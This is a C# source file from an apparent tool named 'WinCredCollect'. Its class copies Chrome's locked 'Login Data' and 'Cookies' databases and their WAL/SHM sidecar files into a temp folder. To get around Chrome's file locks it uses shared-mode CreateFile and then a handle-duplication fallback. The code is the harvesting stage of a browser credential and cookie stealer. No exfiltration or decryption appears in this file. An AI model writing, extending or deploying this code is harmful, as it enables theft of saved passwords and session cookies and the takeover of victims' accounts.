using System;
using System.IO;
using System.Runtime.InteropServices;
using Microsoft.Win32.SafeHandles;

namespace WinCredCollect.IO
{
    /// <summary>
    /// Copy locked browser DB files (Chrome holds Login Data / Cookies open).
    /// Tries normal copy first, then CreateFile with FILE_SHARE_READ|WRITE|DELETE.
    /// </summary>
    public static class FileCopy
    {
        private const uint GENERIC_READ = 0x80000000;
        private const uint FILE_SHARE_ALL = 0x00000007;
        private const uint OPEN_EXISTING = 3;
        private const uint FILE_ATTRIBUTE_NORMAL = 0x80;

        public static string CopyToTemp(string sourcePath, string tempDir = null)
        {
            if (string.IsNullOrEmpty(sourcePath) || !File.Exists(sourcePath))
                return null;

            if (tempDir == null)
                tempDir = Path.Combine(Path.GetTempPath(), "WinCredCollect_" + Guid.NewGuid().ToString("N"));
            Directory.CreateDirectory(tempDir);

            var dest = Path.Combine(tempDir, Path.GetFileName(sourcePath));
            try
            {
                File.Copy(sourcePath, dest, true);
                TryCopySidecar(sourcePath, dest, "-wal");
                TryCopySidecar(sourcePath, dest, "-shm");
                return dest;
            }
            catch
            {
                // fall through
            }

            try
            {
                using (var src = OpenSharedRead(sourcePath))
                using (var dst = new FileStream(dest, FileMode.Create, FileAccess.Write, FileShare.None))
                {
                    src.CopyTo(dst);
                }
                TryCopySidecar(sourcePath, dest, "-wal");
                TryCopySidecar(sourcePath, dest, "-shm");
                return dest;
            }
            catch
            {
                // Chrome Cookies: exclusive lock — DuplicateHandle path (RFC-009)
            }

            if (LockedFileCopy.TryCopy(sourcePath, dest))
            {
                TryCopySidecar(sourcePath, dest, "-wal");
                TryCopySidecar(sourcePath, dest, "-shm");
                return dest;
            }
            return null;
        }

        private static void TryCopySidecar(string sourcePath, string destPath, string suffix)
        {
            var side = sourcePath + suffix;
            if (!File.Exists(side)) return;
            try { File.Copy(side, destPath + suffix, true); } catch { /* ignore */ }
        }

        private static FileStream OpenSharedRead(string path)
        {
            var handle = CreateFileW(path, GENERIC_READ, FILE_SHARE_ALL, IntPtr.Zero, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, IntPtr.Zero);
            if (handle.IsInvalid)
                throw new IOException("CreateFile failed for " + path + " err=" + Marshal.GetLastWin32Error());
            return new FileStream(handle, FileAccess.Read);
        }

        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern SafeFileHandle CreateFileW(
            string lpFileName,
            uint dwDesiredAccess,
            uint dwShareMode,
            IntPtr lpSecurityAttributes,
            uint dwCreationDisposition,
            uint dwFlagsAndAttributes,
            IntPtr hTemplateFile);
    }
}
